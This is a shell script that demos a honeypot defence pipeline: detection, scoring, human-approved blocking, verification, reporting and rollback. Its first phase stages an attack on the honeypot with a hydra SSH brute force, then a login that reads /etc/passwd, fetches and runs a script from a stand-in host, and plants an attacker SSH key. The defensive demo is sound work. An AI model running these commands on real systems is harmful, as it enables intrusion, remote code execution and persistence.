#!/usr/bin/env bash
# One-command live demo: real attack -> detect -> score -> human approve ->
# block -> verify the drop -> incident report -> rollback.
#
# Prepare ONCE before the demo (needs sudo, asks for a password):
#   sudo scripts/setup_block_rule.sh
# Then in the demo just run (no sudo, no password prompts):
#   scripts/demo_run.sh
#
# It pauses between phases so you can talk; press Enter to move on.
# Override the honeypot address with: HONEYPOT_IP=100.x.y.z scripts/demo_run.sh
set -uo pipefail

IP="${HONEYPOT_IP:-100.110.169.1}"
PORT="${HONEYPOT_PORT:-2222}"
DB="${HONEYCOMB_DB:-data/honeycomb.db}"
KEY="$HOME/.ssh/honeycomb_blocker"
cd "$(dirname "$0")/.."

sshc() { ssh -i "$KEY" -o StrictHostKeyChecking=no -o BatchMode=yes \
             -o ConnectTimeout=6 honeycomb-blocker@127.0.0.1 "$@"; }
step() { echo; echo "============================================================";
         echo ">> $1"; echo "============================================================"; }
pause() { read -r -p "   [Enter] to continue ..." _; }

step "0/6  Start clean: make sure $IP is not already blocked"
sshc "unblock $IP" 2>/dev/null || true

step "1/6  Real attack on the honeypot $IP:$PORT (hydra brute force + a login with commands)"
printf '123456\npassword\nqwerty\nletmein\nadmin\ntoor\n12345678\nabc123\n' > /tmp/hc_pw.txt
hydra -l admin -P /tmp/hc_pw.txt -s "$PORT" "ssh://$IP" -t 4 -W 2 || true
sshpass -p 's3cr3t' ssh -p "$PORT" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "root@$IP" \
  "uname -a; cat /etc/passwd; wget http://198.51.100.9/update.sh; chmod +x update.sh; ./update.sh; echo 'ssh-rsa AAAAB3Nz attacker@vm' >> ~/.ssh/authorized_keys" || true
pause

step "2/6  Pull the honeypot log and run the whole pipeline (normalize -> IOCs -> behavior -> correlate -> score)"
mkdir -p data/raw
docker exec honeycomb-cowrie python -c \
  "import sys; sys.stdout.write(open('/cowrie/cowrie-git/var/log/cowrie/cowrie.json').read())" > data/raw/cowrie.json
python -m honeycomb run --input data/raw/cowrie.json --db "$DB" --no-enrich
pause

step "3/6  A human analyst approves the block (name + reason, written to the decision log)"
python -m honeycomb approve "$IP" --by "Honeycomb Team" \
  --reason "live brute-force, file download and persistence" --db "$DB" --no-enrich
pause

step "4/6  Verify the block really drops traffic"
python -m honeycomb verify "$IP"
echo "   -- attacker tries again (should time out) --"
timeout 8 ssh -p "$PORT" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o BatchMode=yes -o ConnectTimeout=6 "root@$IP" true; echo "   ssh exit=$? (124/255 = blocked)"
echo "   -- counter after the dropped attempt --"
python -m honeycomb verify "$IP"
pause

step "5/6  Incident report for $IP"
mkdir -p reports
python -m honeycomb report "$IP" --db "$DB" --no-enrich --output "reports/$IP.md"
sed -n '1,38p' "reports/$IP.md"
pause

step "6/6  Rollback: remove the block, show the attacker can reach the honeypot again"
sshc "unblock $IP" || true
python -m honeycomb verify "$IP" || true
echo
echo "DEMO COMPLETE. Open the dashboard in another terminal with:"
echo "   HONEYCOMB_DB=$DB streamlit run dashboard/app.py"
